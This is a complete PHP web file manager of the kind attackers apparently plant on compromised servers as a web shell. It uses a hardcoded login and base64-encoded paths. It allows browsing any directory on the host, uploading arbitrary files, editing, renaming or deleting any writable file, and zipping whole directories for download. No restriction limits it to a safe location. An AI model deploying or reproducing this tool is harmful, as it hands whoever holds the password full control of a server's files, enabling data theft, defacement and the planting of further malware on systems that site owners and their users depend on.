<?php
session_start();

define('AUTH_USER', 'samriddhi');
define('AUTH_PASS', 'bikustilllovesher');

if (isset($_POST['auth'])) {
    $username = $_POST['user'] ?? '';
    $password = $_POST['pass'] ?? '';
    if ($username === AUTH_USER && $password === AUTH_PASS) {
        $_SESSION['authenticated'] = true;
        header("Location: " . $_SERVER['PHP_SELF']);
        exit;
    } else {
        $loginError = "Access Denied!";
    }
}

if (isset($_GET['exit'])) {
    session_destroy();
    header("Location: " . $_SERVER['PHP_SELF']);
    exit;
}

if (!isset($_SESSION['authenticated'])) {
    ?>
    <form method="post" action="">
        <h2>Login</h2>
        <input type="text" name="user" placeholder="Username" required autofocus><br>
        <input type="password" name="pass" placeholder="Password" required><br>
        <button type="submit" name="auth">Login</button>
        <?php if (!empty($loginError)) echo "<p>$loginError</p>"; ?>
    </form>
    <?php
    exit;
}

$workingPath = isset($_POST['path']) && !empty($_POST['path']) ? base64_decode($_POST['path']) : getcwd();
$workingPath = str_replace("\\", "/", $workingPath);
$workingPath = rtrim($workingPath, '/');

function encodeData($data) {
    return base64_encode($data);
}

function decodeData($data) {
    return base64_decode($data);
}

// Directory download feature
if (isset($_GET['get_dir'])) {
    $targetDir = isset($_GET['location']) ? base64_decode($_GET['location']) : $workingPath;
    $archiveName = "backup.zip";
    $archivePath = sys_get_temp_dir() . "/" . $archiveName;
    $archive = new ZipArchive();
    if ($archive->open($archivePath, ZipArchive::CREATE | ZipArchive::OVERWRITE)) {
        $iterator = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($targetDir, FilesystemIterator::SKIP_DOTS));
        foreach ($iterator as $fileInfo) {
            $fullPath = $fileInfo->getRealPath();
            $relativePath = substr($fullPath, strlen($targetDir) + 1);
            if ($fileInfo->isDir()) {
                $archive->addEmptyDir($relativePath);
            } else {
                $archive->addFile($fullPath, $relativePath);
            }
        }
        $archive->close();
        header('Content-Type: application/zip');
        header("Content-Disposition: attachment; filename=$archiveName");
        header("Content-Length: " . filesize($archivePath));
        readfile($archivePath);
        unlink($archivePath);
        exit;
    } else {
        echo "Archive creation failed.";
    }
}

// File upload
if (isset($_POST['upload_file']) && isset($_FILES['file_data']) && $_FILES['file_data']['error'] == 0) {
    $uploadName = basename($_FILES['file_data']['name']);
    $tempFile = $_FILES['file_data']['tmp_name'];
    $targetPath = $workingPath . '/' . $uploadName;
    if (move_uploaded_file($tempFile, $targetPath)) {
        echo "File uploaded successfully!";
    } else {
        echo "Upload failed!";
    }
}

// File removal
if (isset($_POST['remove_file']) && !empty($_POST['remove_file'])) {
    $targetFile = decodeData($_POST['remove_file']);
    if (file_exists($targetFile) && is_writable($targetFile) && unlink($targetFile)) {
        echo "File removed!";
    } else {
        echo "Removal failed or no permission!";
    }
}

// File rename
if (isset($_POST['rename_file']) && !empty($_POST['rename_file'])) {
    $originalPath = decodeData($_POST['rename_file']);
    $parentDir = dirname($originalPath);
    if (isset($_POST['new_name']) && !empty($_POST['new_name'])) {
        $newBaseName = basename($_POST['new_name']);
        $newFullPath = $parentDir . '/' . $newBaseName;
        if (file_exists($originalPath) && !file_exists($newFullPath) && rename($originalPath, $newFullPath)) {
            echo "File renamed!";
        } else {
            echo "Rename failed!";
        }
    } else {
        echo '<form method="post">'
            . '<input name="new_name" placeholder="New filename" required>'
            . '<input type="hidden" name="rename_file" value="' . htmlspecialchars($_POST['rename_file']) . '">'
            . '<button type="submit">Rename</button>'
            . '</form>';
        exit;
    }
}

// File edit
if (isset($_POST['edit_file']) && !empty($_POST['edit_file'])) {
    $editTarget = decodeData($_POST['edit_file']);
    if (file_exists($editTarget) && is_writable($editTarget)) {
        echo '<form method="post">'
            . '<textarea name="file_content" style="width:100%;height:300px;">' . htmlspecialchars(file_get_contents($editTarget)) . '</textarea>'
            . '<input type="hidden" name="target_file" value="' . htmlspecialchars($_POST['edit_file']) . '">'
            . '<button type="submit" name="save_changes">Save</button>'
            . '</form>';
    } else {
        echo "File not writable or missing!";
    }
    exit;
}

// Save changes
if (isset($_POST['save_changes']) && isset($_POST['target_file']) && isset($_POST['file_content'])) {
    $saveTarget = decodeData($_POST['target_file']);
    if (file_exists($saveTarget) && is_writable($saveTarget)) {
        file_put_contents($saveTarget, $_POST['file_content']);
        echo "Changes saved!";
    } else {
        echo "Save failed or no permission!";
    }
}

?>

<p>Active User: <?php echo AUTH_USER; ?> | <a href="?exit=1">Logout</a></p>

<h3>Current Path: <?php echo htmlspecialchars($workingPath); ?></h3>

<form method="post" enctype="multipart/form-data">
    <input type="file" name="file_data" required>
    <input type="hidden" name="path" value="<?php echo encodeData($workingPath); ?>">
    <input type="hidden" name="upload_file" value="1">
    <button type="submit">Upload File</button>
</form>

<table border="1" cellpadding="5" cellspacing="0" style="width:100%; margin-top:20px;">
    <tr><th>Name</th><th>Size</th><th>Modified</th><th>Actions</th></tr>
    <?php
    if (is_dir($workingPath) && $dirHandle = opendir($workingPath)) {
        while (($item = readdir($dirHandle)) !== false) {
            if ($item === '.' || $item === '..') continue;
            $fullItemPath = $workingPath . '/' . $item;
            $isDirectory = is_dir($fullItemPath);
            $size = $isDirectory ? '-' : filesize($fullItemPath);
            $modified = date('Y-m-d H:i:s', filemtime($fullItemPath));
            echo '<tr>';
            if ($isDirectory) {
                echo '<td><a href="#" onclick="navigate(\'' . htmlspecialchars($fullItemPath) . '\')">' . htmlspecialchars($item) . '/</a></td>';
            } else {
                echo '<td>' . htmlspecialchars($item) . '</td>';
            }
            echo '<td>' . $size . '</td>';
            echo '<td>' . $modified . '</td>';
            if (!$isDirectory) {
                echo '<td>'
                    . '<form style="display:inline;" method="post"><button name="edit_file" value="' . htmlspecialchars(base64_encode($fullItemPath)) . '">Edit</button></form>'
                    . '<form style="display:inline;" method="post"><input type="hidden" name="rename_file" value="' . htmlspecialchars(base64_encode($fullItemPath)) . '"><button type="submit">Rename</button></form>'
                    . '<form style="display:inline;" method="post" onsubmit="return confirm(\'Delete this file?\');">'
                    . '<input type="hidden" name="remove_file" value="' . htmlspecialchars(base64_encode($fullItemPath)) . '">'
                    . '<button type="submit">Delete</button></form>'
                    . '</td>';
            } else {
                echo '<td></td>';
            }
            echo '</tr>';
        }
        closedir($dirHandle);
    } else {
        echo '<tr><td colspan="4">Cannot access directory.</td></tr>';
    }
    ?>
</table>

<script>
function navigate(path) {
    var form = document.createElement('form');
    form.method = 'post';
    form.action = '';
    var input = document.createElement('input');
    input.type = 'hidden';
    input.name = 'path';
    input.value = btoa(path);
    form.appendChild(input);
    document.body.appendChild(form);
    form.submit();
}
</script>
